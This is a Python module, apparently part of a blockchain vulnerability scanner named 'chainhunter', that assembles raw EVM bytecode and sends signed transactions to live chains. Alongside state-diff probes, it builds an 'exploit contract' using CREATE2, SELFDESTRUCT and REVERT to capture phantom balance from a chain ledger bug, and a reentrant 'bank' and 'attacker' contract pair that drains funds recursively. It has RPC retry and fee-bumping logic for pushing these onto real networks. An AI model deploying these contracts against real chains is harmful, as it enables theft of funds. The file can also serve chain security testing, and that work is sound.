"""
evm_engine.py — Camada de interação com a EVM.

Responsabilidades:
  * BytecodeBuilder: monta, byte a byte, o initcode/runtime do "probe contract"
    usado no State Differential Testing (SSTORE -> SELFDESTRUCT -> REVERT).
  * EVMEngine: wrapper sobre web3.py para snapshot de estado, envio de
    transações reais (sendRawTransaction) e traces (debug_traceTransaction
    com fallback gracioso quando a RPC não suporta o namespace debug).

Notas de segurança:
  * Todas as transações são assinadas localmente; a chave privada nunca sai
    do processo.
  * O probe contract NÃO transfere valor para terceiros — o SELFDESTRUCT
    devolve o saldo para o CALLER (a própria carteira de teste).
"""

from __future__ import annotations

import logging
import re
import time
from dataclasses import dataclass, field
from typing import Any, Optional

from eth_account import Account
from eth_account.signers.local import LocalAccount
from eth_utils import keccak
from web3 import Web3
from web3.exceptions import TimeExhausted, Web3RPCError
from web3.middleware import ExtraDataToPOAMiddleware
from web3.types import TxReceipt

logger = logging.getLogger("chainhunter.evm")

# ---------------------------------------------------------------------------
# Constantes
# ---------------------------------------------------------------------------

# Proxy canônico de deploy determinístico (Arachnid's CREATE2 deployer),
# presente na maioria das chains EVM. Permite CREATE2 sem deployar factory.
CREATE2_DEPLOYER_PROXY = "0x4e59b44847b379578588920cA78FbF26c0B4956C"

# Opcode triggers — calldata não-vazio ativa o payload do probe.
TRIGGER_CALLDATA = b"\xde\xad\xbe\xef"

# Gas limits conservadores; as ops do probe são triviais.
GAS_DEPLOY = 350_000
# Funding p/ contrato: 21k de intrínseco + execução do dispatcher
# (CALLDATASIZE/JUMPI/STOP ≈ 50). 21_000 exato estoura gas em EVM saudável.
GAS_FUND = 50_000
# Trigger: CREATE2+CALL(value,conta nova)+SSTORE+REVERT ≈ 100-200k real.
# Margem alta — gas não usado é reembolsado; limite baixo vira OOG e a
# sonda deixa de testar REVERT de verdade.
GAS_TRIGGER = 500_000


# ---------------------------------------------------------------------------
# BytecodeBuilder — assembler mínimo para gerar o probe dinamicamente
# ---------------------------------------------------------------------------


class BytecodeBuilder:
    """
    Monta bytecode EVM em nível de opcode.

    Runtime do probe (pseudo-assembly):

        CALLDATASIZE              ; se há calldata -> payload
        PUSH1 JUMPDEST_ADDR
        JUMPI
        STOP                      ; calldata vazio -> aceita funding ETH
    JUMPDEST:
        PUSH1 0x01  PUSH1 0x00  SSTORE   ; slot0 = 1 (marca de mutação)
        CALLER      SELFDESTRUCT          ; zera saldo -> devolve ao caller
        PUSH1 0x00  PUSH1 0x00  REVERT    ; força rollback

    A sequência SSTORE -> SELFDESTRUCT -> REVERT é o vetor exato do bug:
    numa chain saudável o REVERT restaura saldo E storage; na falha de
    rollback, o ledger interno de "debt"/saldo fica dessincronizado.
    """

    # --- opcodes ---
    STOP = b"\x00"
    PUSH1 = b"\x60"
    PUSH2 = b"\x61"
    PUSH4 = b"\x63"
    PUSH20 = b"\x73"
    CALLVALUE = b"\x34"
    CALLDATASIZE = b"\x36"
    MSTORE = b"\x52"
    CODECOPY = b"\x39"
    CALLER = b"\x33"
    CALLDATACOPY = b"\x37"
    CALLDATALOAD = b"\x35"
    SUB = b"\x03"
    JUMPI = b"\x57"
    JUMPDEST = b"\x5b"
    POP = b"\x50"
    GAS = b"\x5a"
    DUP1 = b"\x80"
    DUP6 = b"\x85"
    CALL = b"\xf1"
    RETURN = b"\xf3"
    REVERT = b"\xfd"
    CREATE2 = b"\xf5"
    SELFDESTRUCT = b"\xff"
    SSTORE = b"\x55"

    @staticmethod
    def _push1(v: int) -> bytes:
        return BytecodeBuilder.PUSH1 + bytes([v])

    @staticmethod
    def _push(v: int) -> bytes:
        """PUSHn mínimo (1..16 bytes) para um valor arbitrário (ex: wei)."""
        n = max(1, (v.bit_length() + 7) // 8)
        if n > 16:
            raise ValueError("valor >128 bits não suportado")
        return bytes([0x5F + n]) + v.to_bytes(n, "big")

    @classmethod
    def build_probe_runtime(cls) -> bytes:
        """Runtime do probe contract."""
        # Layout:
        #   0: 36          CALLDATASIZE
        #   1: 60 05       PUSH1 0x05 (destino do JUMPI)
        #   3: 57          JUMPI
        #   4: 00          STOP          <- calldata vazio (receive ETH)
        #   5: 5b          JUMPDEST      <- início do payload
        #   6: 60 01 60 00 55   SSTORE slot0 = 1
        #  11: 60 00 60 00 fd   REVERT(0,0)
        # NOTA: sem SELFDESTRUCT aqui — ele encerraria o frame com sucesso
        # e o REVERT nunca executaria (trigger sempre status=1, falso
        # "NÃO reverteu" em toda chain). O REVERT alcançável é o que mede
        # se o slot0 é restaurado no rollback.
        return (
            cls.CALLDATASIZE
            + cls._push1(0x05)
            + cls.JUMPI
            + cls.STOP
            + cls.JUMPDEST
            + cls._push1(0x01)
            + cls._push1(0x00)
            + cls.SSTORE
            + cls._push1(0x00)
            + cls._push1(0x00)
            + cls.REVERT
        )

    @classmethod
    def build_initcode(cls, runtime: bytes) -> bytes:
        """Creation code padrão: copia o runtime para memória e RETURN."""
        n = len(runtime)
        if n > 0xFF:
            raise ValueError("runtime >255 bytes: use PUSH2")
        # PUSH1 n, PUSH1 offset, PUSH1 0, CODECOPY, PUSH1 n, PUSH1 0, RETURN
        header = (
            cls._push1(n)
            + cls._push1(0x0C)  # offset do runtime dentro do initcode (12 bytes de header)
            + cls._push1(0x00)
            + cls.CODECOPY
            + cls._push1(n)
            + cls._push1(0x00)
            + cls.RETURN
        )
        assert len(header) == 12
        return header + runtime

    @classmethod
    def build_factory_runtime(cls) -> bytes:
        """
        Runtime de uma factory mínima de CREATE2.

        Convenção de calldata: salt(32B) || initcode(N).
          salt  = CALLDATALOAD(0x00)
          size  = CALLDATASIZE - 0x20
          init  = CALLDATACOPY(dest=0, offset=0x20, size)
          CREATE2(value=0, offset=0, size, salt)
          STOP
        """
        # Desassembly do runtime gerado (19 bytes):
        #   60 00 35            PUSH1 0 CALLDATALOAD   -> [salt]
        #   36 60 20 03         CALLDATASIZE 32 SUB    -> [size, salt]
        #   80 60 20 60 00 37   DUP1 32 0 CALLDATACOPY -> mem[0:size]=init
        #   60 00 60 00 f5      0 0 CREATE2            -> value=0 off=0
        #   00                  STOP
        code = bytearray()
        # salt := calldataload(0)              -> pilha: [salt]
        code += cls._push1(0x00) + b"\x35"  # CALLDATALOAD
        # size := calldatasize - 32            -> pilha: [size, salt]
        code += b"\x36" + cls._push1(0x20) + b"\x03"  # CALLDATASIZE PUSH1 0x20 SUB
        # CALLDATACOPY(destOffset, offset, size): copia o initcode p/ memória.
        # Pilha esperada pelo opcode (topo primeiro): destOffset, offset, size.
        # DUP1 duplica `size`; depois empilhamos offset=0x20 e dest=0x00.
        code += b"\x80" + cls._push1(0x20) + cls._push1(0x00) + b"\x37"  # DUP1 PUSH1 0x20 PUSH1 0 CALLDATACOPY
        # Pilha restante: [size, salt]
        # CREATE2 espera (topo primeiro): value, offset, size, salt.
        # Empilha value=0 e offset=0. Usa PUSH1 0x00 em vez de PUSH0 para
        # compatibilidade com EVMs pré-Shanghai (forks Orbit antigas).
        code += cls._push1(0x00)  # value = 0
        code += cls._push1(0x00)  # offset = 0
        code += b"\xf5"  # CREATE2
        code += cls.STOP
        return bytes(code)

    @classmethod
    def build_factory_initcode(cls) -> bytes:
        return cls.build_initcode(cls.build_factory_runtime())

    @classmethod
    def probe_initcode(cls) -> bytes:
        return cls.build_initcode(cls.build_probe_runtime())

    # ------------------------------------------------------------------
    # Exploit contract — Motor de Exploração Ativa
    # ------------------------------------------------------------------

    @classmethod
    def build_inner_initcode(cls) -> bytes:
        """
        Initcode do contrato interno deployado via CREATE2 dentro do exploit.

        Runtime = `CALLER SELFDESTRUCT` (0x33ff): ao ser chamado com valor,
        devolve todo o saldo ao contrato externo (o CALLER) e se marca para
        destruição — o vetor exato do DEBT bug: a chain deve registrar a
        transferência interna no ledger e desfazê-la num REVERT posterior.
        """
        return cls.build_initcode(cls.CALLER + cls.SELFDESTRUCT)

    @classmethod
    def build_exploit_runtime(
        cls,
        call_value_wei: int,
        yield_target: Optional[bytes] = None,
    ) -> bytes:
        """
        Runtime do contrato exploit (externo). Fluxo no trigger:

            CALLDATASIZE -> se vazio, STOP (aceita funding ETH)
            JUMPDEST:
              1) CODECOPY do initcode interno (embutido no fim do runtime)
              2) CREATE2(value=0, off=0, size=len, salt=1) -> endereço determinístico
              3) [opcional] CALL(yield_target, 0) — delegação de rendimento /
                 manipulação de estado interno quando a rede expõe precompile
              4) CALL(inner, call_value) -> o interno faz SELFDESTRUCT p/ cá
              5) SSTORE slot0 = 1 (marca de mutação / variável "debt")
              6) REVERT(0,0) -> força rollback total

        NOTA: o pai NÃO executa SELFDESTRUCT — ele encerraria o frame com
        sucesso e tornaria o REVERT código morto (o trigger sucederia sem
        testar nada). O teste DEBT exige que o REVERT seja alcançável:
        em implementação íntegra ele desfaz a transferência interna E o
        SSTORE; no bug, o crédito do SELFDESTRUCT interno sobrevive ao
        rollback — detectável pelo diff de saldo do exploit.
        """
        inner_init = cls.build_inner_initcode()
        inner_len = len(inner_init)

        main = bytearray()
        # --- dispatch: calldata vazio = receive; não-vazio = trigger ---
        main += cls.CALLDATASIZE          # 0
        main += cls._push1(0x05)          # destino JUMPDEST (fixo em 5)
        main += cls.JUMPI                 # 3
        main += cls.STOP                  # 4  <- receive() do Solidity
        main += cls.JUMPDEST              # 5  <- início do payload

        # --- 1) mem[0:inner_len] = inner_initcode (via CODECOPY do próprio code) ---
        main += cls._push1(inner_len)     # size
        off_pos = len(main)               # posição do PUSH1 cujo operando é inner_off
        main += cls._push1(0x00)          # offset (patched abaixo)
        main += cls._push1(0x00)          # destOffset
        main += cls.CODECOPY

        # --- 2) CREATE2(value=0, offset=0, size=inner_len, salt=1) ---
        # pilha de empilhamento (fundo->topo): salt, size, offset, value
        main += cls._push1(0x01)          # salt = 1 (determinístico)
        main += cls._push1(inner_len)     # size
        main += cls._push1(0x00)          # offset
        main += cls._push1(0x00)          # value
        main += cls.CREATE2               # -> [inner_addr]

        # --- 3) [opcional] delegação de rendimento / estado interno ---
        if yield_target is not None and len(yield_target) == 20:
            # CALL(gas, yield_target, value=0, in=0,0, out=0,0)
            main += cls._push1(0x00) * 4  # outSize,outOff,inSize,inOff
            main += cls._push1(0x00)      # value
            main += cls.PUSH20 + yield_target
            main += cls.GAS
            main += cls.CALL              # -> [success, inner_addr]
            main += cls.POP               # descarta success

        # --- 4) CALL(inner, call_value_wei) — envia fundos p/ o interno ---
        # CALL espera (topo primeiro): gas, to, value, inOff, inSize, outOff, outSize
        main += cls._push1(0x00) * 4      # outSize,outOff,inSize,inOff
        main += cls._push(call_value_wei) # value (PUSHn variável)
        main += cls.DUP6                  # inner_addr (está na profundidade 6)
        main += cls.GAS
        main += cls.CALL                  # -> [success, inner_addr]
        main += cls.POP                   # descarta success
        main += cls.POP                   # descarta inner_addr

        # --- 5) marca de mutação: slot0 = 1 ---
        main += cls._push1(0x01) + cls._push1(0x00) + cls.SSTORE

        # --- 6) REVERT(0,0) — alcançável: sem SELFDESTRUCT do pai antes ---
        # O inner já devolveu o valor via SELFDESTRUCT dentro do CALL (4);
        # o REVERT do pai decide se esse crédito fica no ledger ou não.
        main += cls._push1(0x00) + cls._push1(0x00) + cls.REVERT

        # inner_initcode é anexado no fim do runtime
        main[off_pos + 1] = len(main)     # patch: operando do PUSH1 = inner_off
        if len(main) > 0xFF:
            raise ValueError("exploit runtime >255 bytes: offset precisa PUSH2")
        return bytes(main) + inner_init

    @classmethod
    def exploit_initcode(
        cls, call_value_wei: int, yield_target: Optional[bytes] = None
    ) -> bytes:
        return cls.build_initcode(
            cls.build_exploit_runtime(call_value_wei, yield_target)
        )

    # ------------------------------------------------------------------
    # Multi-vector probes — Reentrância / Precisão
    # ------------------------------------------------------------------

    WITHDRAW_MARKER = b"\xde\xad\xbe\xef"

    @classmethod
    def build_bank_runtime(cls) -> bytes:
        """
        "Banco" deliberadamente reentrante (30 bytes):

            CALLDATASIZE -> vazio = receive (só guarda ETH)
            JUMPDEST withdraw():
              slot0 += 1           (contador de profundidade — observável)
              CALL(caller, 1 wei)  (dispara receive() do caller ANTES de
                                    qualquer efeito — ordem proposital)
              STOP                 (sem checar success: recursão morre
                                    quando o CALL falha, tx sucede)

        Profundidade de reentrada = slot0 lido depois = saldo ganho pelo
        atacante (1 wei por nível). EVM sadio permite ~fundos/1wei níveis;
        chains que bloqueiam reentrada retornam depth=1.
        """
        code = bytearray()
        code += cls.CALLDATASIZE          # 0
        code += cls._push1(0x05)          # 1
        code += cls.JUMPI                 # 3
        code += cls.STOP                  # 4  receive() segura o ETH
        code += cls.JUMPDEST              # 5
        code += cls._push1(0x00)          # 6  key
        code += b"\x54"                   # 8  SLOAD -> counter
        code += cls._push1(0x01)          # 9
        code += b"\x01"                   # 11 ADD
        code += cls._push1(0x00)          # 12 key
        code += cls.SSTORE                # 14 slot0++
        code += cls._push1(0x00) * 4      # 15 outSize,outOff,inSize,inOff
        code += cls._push1(0x01)          # 23 value = 1 wei
        code += cls.CALLER                # 25 to = caller
        code += cls.GAS                   # 26
        code += cls.CALL                  # 27
        code += cls.POP                   # 28 ignora success
        code += cls.STOP                  # 29
        return bytes(code)

    @classmethod
    def build_attacker_runtime(cls, bank_addr: bytes) -> bytes:
        """
        Atacante reentrante (43 bytes): QUALQUER invocação — receive() com
        valor vindo do bank OU trigger com calldata — chama bank.withdraw()
        com o marker. A reentrada acontece sozinha: bank paga 1 wei, o
        receive() chama withdraw de novo, até esgotar os fundos/gas.
        """
        if len(bank_addr) != 20:
            raise ValueError("bank_addr precisa ter 20 bytes")
        code = bytearray()
        code += cls.PUSH4 + cls.WITHDRAW_MARKER   # 0 marker
        code += cls._push1(0x00)                  # 5
        code += cls.MSTORE                        # 7  mem[28:32] = marker
        code += cls._push1(0x00) * 2              # 8  outSize,outOff
        code += cls._push1(0x04)                  # 12 inSize = 4
        code += cls._push1(0x1c)                  # 14 inOff = 28
        code += cls._push1(0x00)                  # 16 value = 0
        code += cls.PUSH20 + bank_addr            # 18..38 to = bank
        code += cls.GAS                           # 39
        code += cls.CALL                          # 40
        code += cls.POP                           # 41
        code += cls.STOP                          # 42
        return bytes(code)

    @classmethod
    def build_accumulator_runtime(cls) -> bytes:
        """
        Acumulador de precisão (9 bytes): slot0 += CALLVALUE a cada depósito.
        Compara ledger real (balance) com soma registrada (slot0) — chains
        com precisão sub-wei truncam depósitos e divergem.
        """
        return (
            cls.CALLVALUE                 # 0 value
            + cls._push1(0x00)            # 1 key
            + b"\x54"                     # 3 SLOAD
            + b"\x01"                     # 4 ADD
            + cls._push1(0x00)            # 5 key
            + cls.SSTORE                  # 7 slot0 += value
            + cls.STOP                    # 8
        )

    @classmethod
    def build_token_runtime(cls) -> bytes:
        """
        MockWETH minimalista (20 bytes) — "token virtual" para testar a
        conversão nativo→ativo. A cada depósito (qualquer chamada c/ valor):

            slot0 += CALLVALUE   (total supply mintado)
            slot1 += CALLVALUE   (balanço do depositante — modelo
                                  single-holder suficiente p/ o teste)

        Conversão fiel: slot0 == slot1 == Σ depósitos. Em ledger bugado
        (crédito fantasma), o depósito de saldo inexistente minta supply
        descolado do real — o desvio é medido por storage.
        """
        code = bytearray()
        code += cls.CALLVALUE            # 0  value
        code += cls._push1(0x00)         # 1  key0
        code += b"\x54"                  # 3  SLOAD
        code += b"\x01"                  # 4  ADD
        code += cls._push1(0x00)         # 5  key0
        code += cls.SSTORE               # 7  slot0 += value  (supply)
        code += cls.CALLVALUE            # 8  value
        code += cls._push1(0x01)         # 9  key1
        code += b"\x54"                  # 11 SLOAD
        code += b"\x01"                  # 12 ADD
        code += cls._push1(0x01)         # 13 key1
        code += cls.SSTORE               # 15 slot1 += value  (depositor)
        code += cls.STOP                 # 16
        return bytes(code)

    @classmethod
    def token_initcode(cls) -> bytes:
        return cls.build_initcode(cls.build_token_runtime())

    @classmethod
    def bank_initcode(cls) -> bytes:
        return cls.build_initcode(cls.build_bank_runtime())

    @classmethod
    def attacker_initcode(cls, bank_addr_hex: str) -> bytes:
        return cls.build_initcode(
            cls.build_attacker_runtime(bytes.fromhex(bank_addr_hex[2:]))
        )

    @classmethod
    def accumulator_initcode(cls) -> bytes:
        return cls.build_initcode(cls.build_accumulator_runtime())


# ---------------------------------------------------------------------------
# Dataclasses de estado/evidência
# ---------------------------------------------------------------------------


@dataclass
class StateSnapshot:
    """Foto do estado on-chain de um endereço em um bloco específico."""

    block_number: int
    address: str
    balance_wei: int
    nonce: int
    code_hex: str
    storage_slot0: str  # slot usado como "variável de debt" do probe
    timestamp: float = field(default_factory=time.time)

    def to_dict(self) -> dict[str, Any]:
        return {
            "block_number": self.block_number,
            "address": self.address,
            "balance_wei": self.balance_wei,
            "nonce": self.nonce,
            "code_hex": self.code_hex,
            "storage_slot0": self.storage_slot0,
            "timestamp": self.timestamp,
        }


@dataclass
class TxEvidence:
    """Evidência de uma transação on-chain."""

    tx_hash: str
    block_number: int
    status: int
    gas_used: int
    explorer_url: str = ""
    trace: Optional[dict[str, Any]] = None

    def to_dict(self) -> dict[str, Any]:
        return {
            "tx_hash": self.tx_hash,
            "block_number": self.block_number,
            "status": self.status,
            "gas_used": self.gas_used,
            "explorer_url": self.explorer_url,
            "trace": self.trace,
        }


# ---------------------------------------------------------------------------
# EVMEngine — wrapper web3
# ---------------------------------------------------------------------------


class EVMEngine:
    """Encapsula web3.py com foco nas necessidades do scanner."""

    def __init__(self, rpc_url: str, private_key: str, timeout: int = 30) -> None:
        self.w3 = Web3(Web3.HTTPProvider(rpc_url, request_kwargs={"timeout": timeout}))
        if not self.w3.is_connected():
            raise ConnectionError(f"Falha ao conectar na RPC {rpc_url}")
        # chains POA (Polygon Bor, BSC) usam extraData > 32 bytes — o
        # middleware normaliza o campo; inócuo em chains não-POA.
        self.w3.middleware_onion.inject(ExtraDataToPOAMiddleware, layer=0)
        self.account: LocalAccount = Account.from_key(private_key)
        self.chain_id = self.w3.eth.chain_id

    # ---------------- estado ----------------

    def snapshot_state(self, address: str, block: str | int = "latest") -> StateSnapshot:
        """Lê saldo, nonce, code e slot0 do endereço — a base do diff test."""
        checksum = Web3.to_checksum_address(address)
        block_number = self.w3.eth.block_number if block == "latest" else int(block)
        balance = self.w3.eth.get_balance(checksum, block_identifier=block_number)
        nonce = self.w3.eth.get_transaction_count(checksum, block_identifier=block_number)
        code = self.w3.eth.get_code(checksum, block_identifier=block_number)
        slot0 = self.w3.eth.get_storage_at(
            checksum, 0, block_identifier=block_number
        )
        return StateSnapshot(
            block_number=block_number,
            address=checksum,
            balance_wei=balance,
            nonce=nonce,
            code_hex=code.hex(),
            storage_slot0="0x" + slot0.hex(),
        )

    def get_balance(self, address: str) -> int:
        return self.w3.eth.get_balance(Web3.to_checksum_address(address))

    # ---------------- gas / tx ----------------

    def _base_tx(self, to: Optional[str], data: bytes, value: int, gas: int) -> dict:
        tx = {
            "chainId": self.chain_id,
            # "pending" — Cosmos EVMs contam txs pendentes no sequence da
            # conta; "latest" fica stale e causa 'nonce lower than account'.
            "nonce": self.w3.eth.get_transaction_count(
                self.account.address, "pending"
            ),
            "gas": gas,
            "value": value,
            "data": data,
        }
        # EIP-1559 com fallback legacy — algumas Orbit chains não aceitam type-2.
        try:
            latest = self.w3.eth.get_block("latest")
            if "baseFeePerGas" in latest and latest["baseFeePerGas"] is not None:
                # piso de tip da rede — chains POA (Polygon) rejeitam tip
                # abaixo do mínimo do validador (~25 gwei)
                try:
                    tip = max(int(self.w3.eth.max_priority_fee), self.w3.to_wei(2, "gwei"))
                except Exception:
                    tip = self.w3.to_wei(2, "gwei")
                tx["maxFeePerGas"] = int(latest["baseFeePerGas"]) * 2 + tip
                tx["maxPriorityFeePerGas"] = tip
            else:
                raise KeyError
        except Exception:
            tx["gasPrice"] = self.w3.eth.gas_price
        if to:
            tx["to"] = Web3.to_checksum_address(to)
        return tx

    def _bump_fees(self, tx: dict) -> None:
        """Reprice +50% p/ replace-by-fee após timeout de confirmação.

        A tx original fica no mempool do nó que a aceitou mas pode nunca
        minerar (preço abaixo da baseFee corrente ou pool cheio). Como o
        nonce não muda, o reenvio com taxas maiores a substitui.
        """
        for k in ("maxFeePerGas", "maxPriorityFeePerGas", "gasPrice"):
            if k in tx:
                tx[k] = int(tx[k]) * 3 // 2

    def send_tx(self, to: Optional[str], data: bytes, value: int, gas: int) -> TxEvidence:
        """Assina localmente e envia via sendRawTransaction (obrigatório p/ teste real).

        Retries:
        - RPC transitório (-32002 etc.): espera e reenvia.
        - Nó já conhece a tx (already known / nonce too low): aguarda o
          receipt pelo primeiro hash aceito.
        - TimeExhausted (não minerou em 120s): bump de +50% nas taxas e
          reenvio como replace-by-fee (mesmo nonce) — cobre tx dropada
          ou subprecificada em RPCs públicas congestionadas.
        """
        tx = self._base_tx(to, data, value, gas)
        first_hash = None
        tx_hash = None
        receipt = None
        last_exc: Exception | None = None
        for attempt in range(3):
            try:
                signed = self.account.sign_transaction(tx)
                try:
                    tx_hash = self.w3.eth.send_raw_transaction(signed.raw_transaction)
                except Exception as exc:  # noqa: BLE001
                    low = str(exc).lower()
                    # Cosmos SDK: sequence do auth module pode divergir do
                    # getTransactionCount — a mensagem traz o esperado:
                    # 'invalid nonce; got 80, expected 81'
                    m = re.search(r"expected (\d+)", low)
                    if ("invalid nonce" in low or "nonce is lower" in low) and m:
                        tx["nonce"] = int(m.group(1))
                        logger.warning(
                            "nonce divergente — reenviando com nonce=%s",
                            tx["nonce"],
                        )
                        continue  # re-assina e reenvia no próximo attempt
                    if (
                        "already known" in low
                        or "known transaction" in low
                        or "already in mempool" in low
                        or "nonce too low" in low
                        or "underpriced" in low
                    ):
                        # já aceita pelo mempool — espera pelo 1º hash visto
                        tx_hash = first_hash or signed.hash
                    else:
                        raise
                if first_hash is None:
                    first_hash = tx_hash
                receipt = self.w3.eth.wait_for_transaction_receipt(
                    tx_hash, timeout=120
                )
                break
            except Exception as exc:  # noqa: BLE001
                last_exc = exc
                if isinstance(exc, TimeExhausted) or "not in the chain" in str(exc).lower():
                    logger.warning(
                        "tx %s não minerou em 120s — repricing +50%% e reenvio",
                        first_hash,
                    )
                    self._bump_fees(tx)
                else:
                    logger.warning(
                        "RPC transitório (tentativa %d/3): %s", attempt + 1, exc
                    )
                time.sleep(2 * (attempt + 1))
        else:
            raise last_exc  # type: ignore[misc]
        assert tx_hash is not None and receipt is not None
        evidence = TxEvidence(
            tx_hash=tx_hash.hex(),
            block_number=receipt["blockNumber"],
            status=receipt["status"],
            gas_used=receipt["gasUsed"],
        )
        return evidence

    def preflight(self, to: Optional[str], data: bytes, value: int = 0) -> tuple[bool, int | str]:
        """eth_estimateGas — prevê falha antes de enviar (economiza gas em
        testes negativos). Retorna (ok, gas_estimado_ou_motivo)."""
        try:
            est = self.w3.eth.estimate_gas(
                {
                    "from": self.account.address,
                    "to": Web3.to_checksum_address(to) if to else None,
                    "data": data,
                    "value": value,
                }
            )
            return True, int(est)
        except Exception as exc:  # noqa: BLE001
            return False, str(exc)[:200]

    def simulate_call(self, to: str, data: bytes, value: int = 0) -> tuple[bool, str]:
        """
        eth_call pré-flight. Retorna (reverteu?, motivo).
        Não substitui a tx real — serve só para sanity-check e gas estimation.
        """
        try:
            self.w3.eth.call(
                {
                    "from": self.account.address,
                    "to": Web3.to_checksum_address(to),
                    "data": data,
                    "value": value,
                }
            )
            return False, ""
        except Web3RPCError as exc:
            return True, str(exc)
        except Exception as exc:  # reverts genéricos (ContractLogicError etc.)
            return True, str(exc)

    # ---------------- deploy helpers ----------------

    def deploy_create(self, initcode: bytes, gas: int = GAS_DEPLOY) -> tuple[str, TxEvidence]:
        """Deploy via CREATE tradicional (fallback quando CREATE2 indisponível)."""
        ev = self.send_tx(to=None, data=initcode, value=0, gas=gas)
        receipt = self.w3.eth.get_transaction_receipt(bytes.fromhex(ev.tx_hash[2:]))
        addr = receipt["contractAddress"]
        return Web3.to_checksum_address(addr), ev

    def deploy_create2(
        self, initcode: bytes, salt: Optional[bytes] = None,
    ) -> tuple[str, TxEvidence, str]:
        """
        Tenta CREATE2 pelo proxy canônico; se não existir na chain,
        deploya a factory mínima e a usa. Retorna (addr, tx_evidence, método).
        """
        if salt is None:
            salt = keccak(b"chainhunter-probe-" + str(time.time()).encode())

        proxy_code = self.w3.eth.get_code(Web3.to_checksum_address(CREATE2_DEPLOYER_PROXY))
        if len(proxy_code) > 0:
            deployer = CREATE2_DEPLOYER_PROXY
            method = "create2_canonical_proxy"
        else:
            deployer, _ = self.deploy_create(
                BytecodeBuilder.build_factory_initcode(), gas=GAS_DEPLOY
            )
            method = "create2_ephemeral_factory"

        predicted = self.predict_create2(deployer, salt, initcode)
        ev = self.send_tx(to=deployer, data=salt + initcode, value=0, gas=GAS_DEPLOY)
        return predicted, ev, method

    @staticmethod
    def predict_create2(deployer: str, salt: bytes, initcode: bytes) -> str:
        """Endereço determinístico: keccak256(0xff ++ deployer ++ salt ++ keccak(initcode))[12:]."""
        raw = keccak(b"\xff" + bytes.fromhex(deployer[2:]) + salt + keccak(initcode))
        return Web3.to_checksum_address(raw[12:].hex())

    # ---------------- tracing ----------------

    def trace_transaction(self, tx_hash: str) -> Optional[dict[str, Any]]:
        """
        Tenta debug_traceTransaction; se o namespace não existir, tenta
        trace_transaction (OpenEthereum/Erigon). Retorna None se indisponível —
        o scanner continua funcional só com receipts/snapshots.
        """
        try:
            result = self.w3.provider.make_request(
                "debug_traceTransaction",
                [tx_hash, {"tracer": "callTracer", "timeout": "10s"}],
            )
            return result.get("result")
        except Exception as exc:
            logger.info("debug_traceTransaction indisponível: %s", exc)
        try:
            result = self.w3.provider.make_request("trace_transaction", [tx_hash])
            return result.get("result")
        except Exception as exc:
            logger.info("trace_transaction indisponível: %s", exc)
        return None
